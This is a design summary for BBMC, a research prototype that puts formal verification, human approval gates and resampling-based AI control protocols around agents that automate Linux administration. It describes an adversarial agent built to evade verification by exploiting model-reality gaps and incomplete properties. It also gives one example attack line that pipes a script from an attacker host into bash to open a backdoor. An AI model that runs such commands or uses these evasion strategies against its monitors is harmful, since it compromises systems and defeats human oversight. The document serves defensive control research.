# BBMC Design Summary

**Status:** Executive Overview
**Version:** 0.1.0
**Audience:** New contributors, reviewers, decision-makers

---

## What Is This?

**BBMC** (BashBench Model Checker) is a prototype system for **formally verified Linux sysadmin automation** with a focus on **AI Control evaluation**. It operates on two tracks:

### Track 1: Helpful Agent Verification
System administration split into:
1. **Pure planning** (deterministic, type-checked, verified)
2. **Bounded effectful execution** (model-checked, human-approved, monitored)

**Goal:** Enable trustworthy AI-assisted automation through formal verification.

### Track 2: Adversarial Control Evaluation
Test whether formal verification and resampling protocols can prevent **intentionally subversive AI agents** from causing harm in realistic multi-step environments.

**Goal:** Measure attack success rate and validate control protocol effectiveness.

**Research question:** *Can formal verification (TLA+ model checking) defend against adversarial agents attempting to bypass safety properties?*

---

## Core Insights

### Track 1: Verification-First Automation

Traditional automation (Ansible, Terraform, shell scripts) executes **optimistically**: run commands, hope they work, check afterwards. Failures cascade; rollbacks are best-effort.

**BBMC inverts this**: **Verify first, execute only if proven safe.**

```
Traditional:  Plan → Execute → (Maybe) Check → (Maybe) Rollback
BBMC:         Plan → Verify → Human Approve → Execute → Monitor
```

### Track 2: Formal Verification as Control Protocol

Existing AI Control research (Bhatt et al., 2025) uses **resampling protocols**: generate k plans, execute the least suspicious one. Attack success: 58% → 7%.

**BBMC adds formal methods**: Can TLA+ model checking provide **deterministic safety guarantees** that complement probabilistic resampling?

```
Resampling only:  Plan × k → Score → Execute least suspicious
FV only:          Plan → TLA+ → PASS/FAIL → Execute if PASS
FV + Resampling:  Plan × k → TLA+ × k → Execute least suspicious PASS
```

**Hypothesis:** Formal verification catches attacks that resampling misses (and vice versa).

---

## Architecture at a Glance

```
┌─────────────────────────────────────────────────────────────┐
│                      AGENT LAYER (Untrusted)                │
│  PlannerAgent (Pydantic AI) → Plan (YAML)                   │
└────────────────────────┬────────────────────────────────────┘
                         │
                         ↓
┌─────────────────────────────────────────────────────────────┐
│                   PURE CORE (Type-Safe, Testable)           │
│  • State Abstraction: ConcreteOS → AbstractState            │
│  • Command DSL: YAML → Pydantic Models                      │
│  • Properties: LTL/CTL checkers                             │
│  • Compiler: (Plan, State, Props) → TLA+                    │
└────────────────────────┬────────────────────────────────────┘
                         │
                         ↓
┌─────────────────────────────────────────────────────────────┐
│              VERIFICATION ENGINE (Apalache via Docker)      │
│  TLA+ Spec → Model Checking → PASS/FAIL + Counterexample   │
└────────────────────────┬────────────────────────────────────┘
                         │
                         ↓ (only if PASS)
┌─────────────────────────────────────────────────────────────┐
│                      HUMAN GATE                             │
│  Review Plan + Verification Result → Approve/Reject         │
└────────────────────────┬────────────────────────────────────┘
                         │
                         ↓ (only if approved)
┌─────────────────────────────────────────────────────────────┐
│            EXECUTOR (Effectful, Sealed, Logged)             │
│  Run commands, check properties, compensate on failure      │
└────────────────────────┬────────────────────────────────────┘
                         │
                         ↓
┌─────────────────────────────────────────────────────────────┐
│                   RUNTIME MONITOR                           │
│  Final property check, alert on violations                  │
└─────────────────────────────────────────────────────────────┘
```

---

## Key Components

### 1. **AbstractState** (`core/state.py`)
- **Purpose:** Small, typed representation of OS state
- **Contents:** Users, services, firewall rules, file permissions, packages
- **Pydantic models:** Immutable, validated, with derived queries (`count_sudoers()`, `open_ports()`)

### 2. **Plan DSL** (`core/dsl.py`)
- **Purpose:** Type-safe command sequences
- **Format:** YAML → Pydantic models
- **Allowlist:** Only `useradd`, `usermod`, `systemctl`, `chmod`, `ufw`, etc.
- **Compensations:** Every destructive command has a rollback

### 3. **Properties** (`core/properties.py`)
- **Purpose:** LTL/CTL safety properties
- **Examples:**
  - `G (count_sudoers >= 1)` — Never lock out admin
  - `G (∀port. open(port) → approved(port))` — Only approved ports
  - `F (running(nginx))` — Service eventually runs
- **Implementation:** Python functions over state sequences, translated to TLA+

### 4. **Model Compiler** (`core/compiler.py`)
- **Purpose:** Generate TLA+ specs from plans
- **Input:** Plan + AbstractState + Properties
- **Output:** `.tla` file for Apalache
- **Bounds:** Max depth 64, max 100 users, max 50 services

### 5. **Apalache Integration** (`io/modelchecker.py`)
- **Purpose:** Run model checking via Docker
- **Workflow:** `docker run ... apalache check spec.tla`
- **Output:** PASS/FAIL/TIMEOUT + counterexample trace

### 6. **Executor** (`io/executor.py`)
- **Purpose:** Run approved plans on real system
- **Modes:** Dry-run (simulate) or Live (execute)
- **Safety:** Allowlist, arg sanitization, compensation chains, audit logs

### 7. **PlannerAgent** (`agents/planner.py`)
- **Purpose:** Synthesize plans from natural language goals
- **Tech:** Pydantic AI with structured outputs
- **Tools:** Query state, lookup properties, reference BashBench tasks

### 8. **AdversarialAgent** (`agents/adversarial.py`) [Track 2]
- **Purpose:** Generate plans that attempt to bypass verification while violating properties
- **Strategy:** Exploit model-reality gaps, incomplete properties, compiler limitations
- **Evaluation:** Attack success rate measurement

### 9. **SuspicionScorer** (`control/suspicion.py`) [Track 2]
- **Purpose:** Quantify "suspiciousness" of plans
- **Metrics:** Unnecessary commands, network ops, unusual paths, missing compensations
- **Output:** Suspicion score ∈ [0, 1], higher = more suspicious

### 10. **ResamplingCoordinator** (`control/resampling.py`) [Track 2]
- **Purpose:** Implement Bhatt et al.'s resampling protocol
- **Workflow:** Generate k plans → Verify all → Score suspicion → Execute least suspicious PASS
- **Metric:** Reduction in attack success rate

---

## Safety Mechanisms

| Mechanism | Layer | Effect | Track |
|-----------|-------|--------|-------|
| **Type system** | Pure | Catch schema errors at parse time | 1, 2 |
| **Allowlist** | DSL | Only whitelisted commands accepted | 1, 2 |
| **Model checking** | Verification | Catch property violations before execution | 1, 2 |
| **Human gate** | Process | Approval required for live changes | 1 |
| **Compensations** | Executor | Rollback on failure | 1, 2 |
| **Runtime monitor** | Post-execution | Detect violations missed by MC | 1, 2 |
| **Audit log** | All stages | Immutable record of every action | 1, 2 |
| **Resampling** | Control | Generate k plans, execute least suspicious | 2 |
| **Suspicion scoring** | Control | Quantify plan anomalies | 2 |

**Defense in depth:** Multiple independent layers. Bypassing one doesn't compromise safety.

**Track 2 additions:** Resampling and suspicion scoring add probabilistic defenses that complement formal verification's deterministic guarantees.

---

## BashBench Integration

**BashBench** is a corpus of 257 Bash/shell scripting tasks. We use it to:

1. **Ground experiments:** Test on realistic sysadmin scenarios
2. **Derive properties:** Map task success criteria → LTL formulas
3. **Evaluate agents:** Measure plan synthesis success rate

**Workflow:**

1. Select in-scope tasks (user management, services, firewall, permissions)
2. Create `bashbench_map.json`: Task ID → {atoms, properties, commands}
3. Use `PlannerAgent` to synthesize plans for tasks
4. Adapt BashBench pytest tests → runtime monitors

**Target:** >80% success rate on 30-40 in-scope tasks.

---

## AI Control Connection (Track 2)

This project explicitly builds on **"Ctrl-Z: Controlling AI Agents via Resampling"** (Bhatt et al., 2025):

### Their Innovation: Resampling Protocols
- **Problem:** Can monitoring prevent intentionally subversive AI agents from executing malicious code?
- **Setting:** BashBench tasks where agents try to hide attacks across multiple steps
- **Solution:** Resample k completions, execute the least suspicious one
- **Results:** Attack success 58% → 7% (5% usefulness cost)

### Our Contribution: Formal Verification + Resampling
- **Question:** Can TLA+ model checking provide stronger guarantees than probabilistic sampling alone?
- **Hypothesis:** Formal verification catches attacks that resampling misses (e.g., subtle property violations that appear benign under suspicion scoring)
- **Experiment:** Compare three protocols:
  1. **FV only:** Model checking without resampling
  2. **Resampling only:** Bhatt et al.'s protocol
  3. **FV + Resampling:** Combined approach

### Expected Research Contributions
1. **Empirical:** Which attacks does each protocol catch/miss?
2. **Theoretical:** What's the relationship between deterministic verification (proofs) and probabilistic resampling (evidence)?
3. **Practical:** What's the performance/safety trade-off for combining both?

### Key Difference from Bhatt et al.
- **They focus on:** Runtime behavioral analysis (suspicion scoring)
- **We add:** Static analysis via formal methods (TLA+ proofs)
- **Complementary:** MC finds logical inconsistencies, resampling finds behavioral anomalies

**Example:**
- Attack: `useradd eve && curl attacker.com/backdoor | bash`
- Resampling: Might not catch if all k samples include the curl (agent is deterministic)
- FV: Can catch if network ops are not modeled (property violation: unmodeled side effect)
- Combined: Catches both classes of attacks

---

## Data Flow (One Plan's Journey)

```
1. Human: "Ensure nginx runs on port 443"
          ↓
2. PlannerAgent: Generates Plan (YAML)
          ↓
3. Validator: Parses YAML → Plan (Pydantic)
          ↓
4. Snapshot: Captures current AbstractState
          ↓
5. Compiler: (Plan, State, Props) → TLA+ spec
          ↓
6. Apalache: Checks spec → PASS
          ↓
7. Human: Reviews, approves (JWT token)
          ↓
8. Executor: Runs commands, logs audit trail
          ↓
9. Monitor: Checks final state, properties hold
          ↓
10. Success: System updated safely
```

**Time budget:** <15s (median), <60s (95th percentile)

---

## Technology Stack

| Layer | Tech |
|-------|------|
| **Language** | Python 3.13+ |
| **Type checking** | Pyright (via `ty`) |
| **Validation** | Pydantic 2.x |
| **Agents** | Pydantic AI |
| **Model checker** | Apalache (TLA+) |
| **Testing** | pytest, Hypothesis |
| **Linting** | Ruff |
| **Benchmark** | BashBench (Bhatt et al.) |

---

## Project Structure

```
bbmc/
├── src/bbmc/
│   ├── core/              # Pure components (state, dsl, properties, compiler)
│   ├── io/                # Effectful (snapshot, executor, monitor, modelchecker)
│   ├── agents/            # Pydantic AI agents (planner, refiner)
│   └── bashbench/         # BashBench integration (loader, mapper, test_adapter)
├── tests/
│   ├── core/              # Unit tests (pure)
│   ├── integration/       # Integration tests (with Docker, VMs)
│   ├── benchmarks/        # Performance tests
│   └── fixtures/          # Golden files (plans, states, TLA+ specs)
├── docs/
│   ├── ARCHITECTURE.md            # System design
│   ├── COMPONENT-SPECS.md         # Detailed module specs
│   ├── VERIFICATION-PIPELINE.md   # Pipeline stages
│   ├── TESTING-AND-EVALUATION.md  # Testing strategy
│   └── DESIGN-SUMMARY.md          # This file
└── data/
    └── bashbench.json     # BashBench corpus
```

---

## Development Workflow

### 1. Add a New Command (e.g., `chown`)

1. Define `ChownArgs(CommandArgs)` in `core/dsl.py`
2. Add `"chown"` to `ALLOWLIST`
3. Implement TLA+ action in `core/compiler.py`
4. Write unit tests (positive, negative, edge cases)
5. Run: `uv run ruff format && uv run ruff check --fix && uv run ty check`
6. Submit PR

### 2. Add a New Property

1. Define formula (LTL/CTL) in `core/properties.py`
2. Implement `checker: Callable[[Sequence[AbstractState]], None]`
3. Implement `to_tla() → str` method
4. Write tests (traces that satisfy/violate)
5. Add to `PROPERTIES` registry

### 3. Test a Plan End-to-End

```bash
# Dry-run mode (safe, no execution)
bbmc plan "Add user alice to sudo group" \
  --properties never_lock_out_admin \
  --dry-run

# Output:
# ✓ Stage 1: Validation PASS
# ✓ Stage 2: State snapshot captured
# ✓ Stage 3: Compiled to TLA+
# ✓ Stage 4: Model checking PASS
# [Human approval prompt]
# ✓ Stage 6: Dry-run completed (no changes)
```

---

## Evaluation Metrics

### Track 1: Helpful Agent Verification

#### Soundness (Safety)
- **No false PASSes:** If MC says PASS, execution never violates properties
- **Target:** 100% on 50 violation-injected plans

#### Completeness (Liveness)
- **Safe plans verify:** True positive rate
- **Target:** >80% on BashBench in-scope tasks

#### Performance
- **Verification time:** <10s median
- **E2E pipeline:** <15s median (no human delay)

#### Agent Quality
- **Parse rate:** >95% (agent outputs valid YAML)
- **Verification rate:** >70% (valid plans pass MC)
- **Human approval rate:** >90% (PASSed plans approved)

### Track 2: Adversarial Control Evaluation

#### Attack Success Rate (Primary Metric)
- **Definition:** % of adversarial plans that execute harmful code despite passing verification
- **Measurement:** Generate 100 adversarial plans, run through pipeline, check violations
- **Target:** <10% (match/improve on Bhatt et al.'s 7%)

#### Usefulness Cost
- **Definition:** Performance degradation on legitimate tasks due to control protocol
- **Measurement:** Compare success rate/latency with/without resampling+FV
- **Target:** <10% (match Bhatt et al.'s 5%)

#### Protocol Comparison
- **FV only:** Attack success rate with model checking alone
- **Resampling only:** Attack success rate with Bhatt et al.'s protocol
- **FV + Resampling:** Attack success rate with combined approach
- **Hypothesis:** Combined < min(FV only, Resampling only)

#### Coverage Analysis
- **Model-reality gaps:** % of attacks exploiting unmodeled side effects
- **Property incompleteness:** % of attacks violating safety but not properties
- **Compiler bugs:** % of attacks exploiting TLA+ compilation errors

---

## Limitations (Known Scope)

1. **Single-node only:** No distributed plans (yet)
2. **Bounded model checking:** Depth limit (64 steps)
3. **No application logic:** Only sysadmin state (users, services, firewall, files, packages)
4. **No databases:** Postgres, MySQL explicitly out of scope
5. **Synchronous:** Assumes quiescent system (no concurrent changes)
6. **Trust in Apalache:** We assume the model checker is sound

---

## Research Questions

### Track 1: Helpful Agent Verification
1. **Can LLMs synthesize verifiable plans?** (Measure: success rate on BashBench)
2. **Is bounded MC sufficient for sysadmin tasks?** (Measure: depth needed to catch violations)
3. **Do compensations reliably restore state?** (Measure: rollback success rate)
4. **Can properties be derived from task descriptions?** (Measure: automated mapping accuracy)

### Track 2: Adversarial Control Evaluation
5. **Can formal verification catch attacks that resampling misses?** (Measure: attack success rate per protocol)
6. **What model-reality gaps do adversaries exploit?** (Measure: attack vector distribution)
7. **Is property incompleteness a vulnerability?** (Measure: % attacks violating safety but not properties)
8. **What's the optimal k for resampling?** (Measure: attack success vs. latency trade-off)
9. **Can adversaries exploit bounded MC?** (Measure: attacks requiring >64 steps to manifest)

### Cross-Track
10. **Does FV + Resampling outperform either alone?** (Measure: comparative attack success rates)
11. **What's the usefulness cost of defense in depth?** (Measure: legitimate task performance degradation)

---

## Next Steps

### Phase 1: Track 1 Foundation (Weeks 1-6)

**Weeks 1-2:** Core components
1. Implement `core/*` modules (state, dsl, properties, compiler)
2. Write comprehensive unit tests + property-based tests
3. Verify type checking passes

**Weeks 3-4:** Verification pipeline
1. Implement Apalache integration
2. Test TLA+ compilation + model checking
3. Run on 5 hand-crafted plans

**Weeks 5-6:** Agent integration
1. Build PlannerAgent (Pydantic AI)
2. Integrate BashBench tasks
3. Evaluate on 30 tasks
4. Implement live Executor (with human gate)

### Phase 2: Track 2 Adversarial Evaluation (Weeks 7-10)

**Weeks 7-8:** Adversarial components
1. Implement AdversarialAgent (prompt engineering for bypass attempts)
2. Build SuspicionScorer (heuristics for plan anomalies)
3. Test: Generate 100 adversarial plans, measure baseline attack success

**Weeks 9-10:** Resampling protocol
1. Implement ResamplingCoordinator
2. Test three protocols: FV only, Resampling only, FV + Resampling
3. Measure attack success rates, usefulness costs
4. Analyze: Which attacks does each protocol catch/miss?

### Phase 3: Analysis & Write-Up (Weeks 11-14)

**Weeks 11-12:** Comparative evaluation
1. Identify model-reality gaps exploited by adversaries
2. Catalog property incompleteness vulnerabilities
3. Tune resampling parameter k (trade-off analysis)

**Weeks 13-14:** Research output
1. Write paper: "Formal Verification as AI Control Protocol"
2. Generate plots: Attack success vs. protocol, usefulness cost, coverage
3. Open-source release with documentation

---

## How to Contribute

1. **Read the docs:** Start with this file, then ARCHITECTURE.md
2. **Pick a component:** See open issues or component specs
3. **Follow discipline:**
   - Pydantic for all data structures
   - Type hints mandatory
   - Run `uv run ruff format && uv run ruff check --fix && uv run ty check` before commit
4. **Write tests:** Unit tests + integration tests
5. **Submit PR:** Include rationale, test coverage report

---

## Philosophy

This system embodies a **paranoid worldview**:

- **Agents cannot be trusted:** They hallucinate, make mistakes, or are adversarial
- **Effects are irreversible:** A deleted user, a misconfigured firewall—these have consequences
- **Verification is cheap:** Compared to fixing a broken production system
- **Types are theorems:** Every type annotation is a proof obligation
- **Monitoring is mandatory:** Verification can miss edge cases; monitors catch them

**Motto:** *"Verify, then trust. Monitor forever."*

---

## References

### Research Foundation
- **Ctrl-Z:** Bhatt et al. (2025), "Ctrl-Z: Controlling AI Agents via Resampling"
  - Paper: https://arxiv.org/abs/2504.10374
  - Website: https://bashcontrol.com
  - Key contribution: Resampling protocols reduce attack success 58% → 7%
- **BashBench:** 257-task corpus for evaluating AI agents in system administration
  - See also: `plans/BASHBENCH-USAGE.md`, `plans/AI-CONTROL-ANALYSIS.md`

### Technical Stack
- **Apalache:** TLA+ model checker - https://apalache-mc.org
- **TLA+:** Lamport, "Specifying Systems" - https://lamport.azurewebsites.net/tla/tla.html
- **Pydantic:** Data validation library - https://docs.pydantic.dev
- **Pydantic AI:** Agent framework - https://ai.pydantic.dev

---

## Contact

- **Maintainer:** Quinn Dougherty (quinn.dougherty.forall@gmail.com)
- **Issues:** https://github.com/your-org/bbmc/issues
- **Docs:** https://bbmc.readthedocs.io (future)

---

*End of DESIGN-SUMMARY.md.*

This is not a tool; it is a **discipline**. Every plan is a conjecture. Every verification is a proof. Every execution is an experiment. We proceed with caution, measurement, and—above all—**paranoia**.
